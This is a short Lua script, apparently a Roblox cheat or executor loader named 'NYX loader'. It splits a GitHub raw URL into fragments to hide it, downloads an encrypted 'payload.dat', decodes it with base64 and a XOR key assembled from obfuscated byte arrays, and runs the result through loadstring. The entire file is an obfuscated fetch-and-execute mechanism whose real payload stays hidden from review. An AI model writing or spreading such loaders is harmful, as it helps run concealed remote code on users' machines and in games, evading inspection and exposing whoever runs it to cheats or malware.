local _u="https://raw.githu".."busercontent.com/".."N4XI/proof-crypti".."d-cam/main/payloa".."d.dat"
local _ka={222,29,110,123,39,199,229,151,31,214,215,65,163,203,172,90,215,6,218,143}
local _kb={211,174,98,95,147,250,5,25,165,117,42,206,187,85,57,10,24,71,214,232,56,254,250,133}
local _kc={29,245,66,198,163,118,209,85,59,20,64,138,248,36,167,165,193,117,50,113}
local _k={}
for i=1,#_ka do _k[i]=_ka[i] end
for i=1,#_kb do _k[#_k+1]=bit32.bxor(_kb[i],0x5A) end
for i=1,#_kc do _k[#_k+1]=bit32.bxor(_kc[i],0xA5) end
local _raw=game:HttpGet(_u)
_raw=_raw:gsub("%s+","")
local _dec=base64_decode(_raw)
local _out={}
local _n=#_k
for i=1,#_dec do
  local j=(i-1)%_n+1
  _out[i]=string.char(bit32.bxor(string.byte(_dec,i),_k[j]))
end
local _src=table.concat(_out)
local _fn,_err=loadstring(_src,"@NYX/ProofCryptidCam")
if not _fn then error("NYX loader: "..tostring(_err)) end
return _fn()